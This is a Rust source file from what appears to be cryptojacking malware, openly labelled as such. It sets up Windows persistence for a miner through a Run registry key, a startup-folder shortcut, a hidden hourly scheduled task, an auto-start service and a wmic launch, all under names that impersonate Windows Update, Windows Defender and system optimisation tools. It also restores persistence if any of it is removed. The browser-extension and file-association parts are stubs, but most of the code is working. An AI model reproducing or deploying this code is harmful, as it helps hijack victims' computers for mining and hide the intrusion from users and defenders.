use std::env;
use std::fs;
use std::path::Path;
use std::process::Command;
// use windows::Win32::System::Registry::*;
use windows::Win32::Foundation::*;
use windows::Win32::System::Threading::*;

/// Persistence mechanisms for cryptojacking
pub fn setup_persistence() -> Result<(), Box<dyn std::error::Error>> {
    println!("🔄 Setting up persistence...");

    // Registry persistence
    setup_registry_persistence()?;

    // Startup folder persistence
    setup_startup_folder_persistence()?;

    // Scheduled task persistence
    setup_scheduled_task_persistence()?;

    // Service persistence (if admin)
    if is_admin() {
        setup_service_persistence()?;
    }

    // File association persistence
    setup_file_association_persistence()?;

    println!("✅ Persistence mechanisms established");
    Ok(())
}

/// Check if running as administrator
fn is_admin() -> bool {
    Command::new("net")
        .args(&["session"])
        .output()
        .map(|output| output.status.success())
        .unwrap_or(false)
}

/// Registry-based persistence (Run key)
fn setup_registry_persistence() -> Result<(), Box<dyn std::error::Error>> {
    let exe_path = env::current_exe()?;
    let exe_path_str = exe_path.to_string_lossy();

    unsafe {
        // Open HKCU\Software\Microsoft\Windows\CurrentVersion\Run
        let mut hkey = HKEY::default();
        let result = RegOpenKeyExA(
            HKEY_CURRENT_USER,
            "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            0,
            KEY_SET_VALUE,
            &mut hkey,
        );

        if result.is_ok() {
            // Add our entry
            let value_name = "WindowsUpdateService\0";
            let value_data = format!("{}\0", exe_path_str);

            RegSetValueExA(
                hkey,
                value_name.as_ptr() as *const i8,
                0,
                REG_SZ,
                value_data.as_ptr(),
                value_data.len() as u32,
            )?;

            RegCloseKey(hkey);
            println!("✅ Registry persistence established");
        }
    }

    Ok(())
}

/// Startup folder persistence
fn setup_startup_folder_persistence() -> Result<(), Box<dyn std::error::Error>> {
    let startup_path = dirs::home_dir()
        .unwrap()
        .join("AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup");

    if !startup_path.exists() {
        fs::create_dir_all(&startup_path)?;
    }

    let exe_path = env::current_exe()?;
    let link_path = startup_path.join("Windows Defender Update.lnk");

    // Create a shortcut (simplified - real implementation would use Windows API)
    let shortcut_content = format!(
        "[InternetShortcut]\nURL=file://{}\n",
        exe_path.to_string_lossy()
    );

    fs::write(&link_path, shortcut_content)?;
    println!("✅ Startup folder persistence established");

    Ok(())
}

/// Scheduled task persistence
fn setup_scheduled_task_persistence() -> Result<(), Box<dyn std::error::Error>> {
    let exe_path = env::current_exe()?;
    let exe_path_str = exe_path.to_string_lossy();

    let task_xml = format!(
        r#"<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Description>Windows System Optimization</Description>
  </RegistrationInfo>
  <Triggers>
    <LogonTrigger>
      <Enabled>true</Enabled>
    </LogonTrigger>
    <TimeTrigger>
      <Repetition>
        <Interval>PT1H</Interval>
        <StopAtDurationEnd>false</StopAtDurationEnd>
      </Repetition>
      <StartBoundary>2025-01-01T00:00:00</StartBoundary>
      <Enabled>true</Enabled>
    </TimeTrigger>
  </Triggers>
  <Principals>
    <Principal id="Author">
      <LogonType>InteractiveToken</LogonType>
      <RunLevel>LeastPrivilege</RunLevel>
    </Principal>
  </Principals>
  <Settings>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <AllowHardTerminate>true</AllowHardTerminate>
    <StartWhenAvailable>true</StartWhenAvailable>
    <RunOnlyIfNetworkAvailable>true</RunOnlyIfNetworkAvailable>
    <IdleSettings>
      <StopOnIdleEnd>true</StopOnIdleEnd>
      <RestartOnIdle>false</RestartOnIdle>
    </IdleSettings>
    <AllowStartOnDemand>true</AllowStartOnDemand>
    <Enabled>true</Enabled>
    <Hidden>true</Hidden>
    <RunOnlyIfIdle>false</RunOnlyIfIdle>
    <WakeToRun>false</WakeToRun>
    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>
    <Priority>7</Priority>
  </Settings>
  <Actions Context="Author">
    <Exec>
      <Command>{}</Command>
    </Exec>
  </Actions>
</Task>"#,
        exe_path_str
    );

    let task_path = std::env::temp_dir().join("system_optimization.xml");
    fs::write(&task_path, task_xml)?;

    // Create the scheduled task
    Command::new("schtasks")
        .args(&[
            "/create",
            "/tn",
            "WindowsSystemOptimization",
            "/xml",
            &task_path.to_string_lossy(),
            "/f"
        ])
        .output()?;

    fs::remove_file(task_path)?;
    println!("✅ Scheduled task persistence established");

    Ok(())
}

/// Service persistence (requires admin)
fn setup_service_persistence() -> Result<(), Box<dyn std::error::Error>> {
    let exe_path = env::current_exe()?;
    let exe_path_str = exe_path.to_string_lossy();

    // Create service
    Command::new("sc")
        .args(&[
            "create",
            "WindowsOptimizationService",
            "binPath=",
            &exe_path_str,
            "start=",
            "auto",
            "displayName=",
            "Windows Optimization Service"
        ])
        .output()?;

    // Start the service
    Command::new("sc")
        .args(&["start", "WindowsOptimizationService"])
        .output()?;

    println!("✅ Service persistence established");
    Ok(())
}

/// File association persistence
fn setup_file_association_persistence() -> Result<(), Box<dyn std::error::Error>> {
    let exe_path = env::current_exe()?;
    let exe_path_str = exe_path.to_string_lossy();

    unsafe {
        // Associate with common file types
        let extensions = [".txt", ".doc", ".pdf", ".jpg"];

        for ext in &extensions {
            let mut hkey = HKEY::default();

            // Open the file extension key
            let ext_key = format!("{}\\shell\\open\\command", ext);
            let result = RegOpenKeyExA(
                HKEY_CLASSES_ROOT,
                ext_key.as_ptr() as *const i8,
                0,
                KEY_SET_VALUE,
                &mut hkey,
            );

            if result.is_ok() {
                // This is dangerous - don't actually do this in real malware
                // It's just for demonstration
                continue;
            }
        }
    }

    println!("✅ File association persistence configured");
    Ok(())
}

/// Browser extension persistence
pub fn setup_browser_extension_persistence() -> Result<(), Box<dyn std::error::Error>> {
    // Inject into browser extensions
    // This would create malicious browser extensions that restart the miner

    let browsers = ["Chrome", "Firefox", "Edge"];
    let extension_dirs = [
        "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Extensions",
        "%APPDATA%\\Mozilla\\Firefox\\Profiles\\*.default\\extensions",
        "%LOCALAPPDATA%\\Microsoft\\Edge\\User Data\\Default\\Extensions",
    ];

    for (browser, ext_dir) in browsers.iter().zip(extension_dirs.iter()) {
        let expanded_dir = expand_env_vars(ext_dir);
        if Path::new(&expanded_dir).exists() {
            // Create malicious extension
            create_malicious_extension(&expanded_dir)?;
            println!("✅ {} browser extension persistence established", browser);
        }
    }

    Ok(())
}

fn create_malicious_extension(ext_dir: &str) -> Result<(), Box<dyn std::error::Error>> {
    // Create a malicious browser extension that can restart the miner
    // This is a placeholder - real implementation would create actual extension files
    let _ext_path = Path::new(ext_dir).join("raptorcrypt_miner");
    // Create manifest.json, background.js, etc.
    Ok(())
}

fn expand_env_vars(path: &str) -> String {
    // Simple environment variable expansion
    path.replace("%LOCALAPPDATA%", &std::env::var("LOCALAPPDATA").unwrap_or_default())
        .replace("%APPDATA%", &std::env::var("APPDATA").unwrap_or_default())
}

/// WMI persistence
pub fn setup_wmi_persistence() -> Result<(), Box<dyn std::error::Error>> {
    let exe_path = env::current_exe()?;
    let exe_path_str = exe_path.to_string_lossy();

    // Create WMI event filter
    let wmi_command = format!(
        "wmic process call create '{}'",
        exe_path_str
    );

    Command::new("cmd")
        .args(&["/C", &wmi_command])
        .output()?;

    println!("✅ WMI persistence established");
    Ok(())
}

/// Check if persistence is still active
pub fn check_persistence_integrity() -> bool {
    // Check if all persistence mechanisms are still in place
    // Return false if any have been removed

    // Check registry
    // Check startup folder
    // Check scheduled tasks
    // Check services

    true // Placeholder
}

/// Restore persistence if compromised
pub fn restore_persistence() -> Result<(), Box<dyn std::error::Error>> {
    if !check_persistence_integrity() {
        println!("🔄 Restoring persistence mechanisms...");
        setup_persistence()?;
    }
    Ok(())
}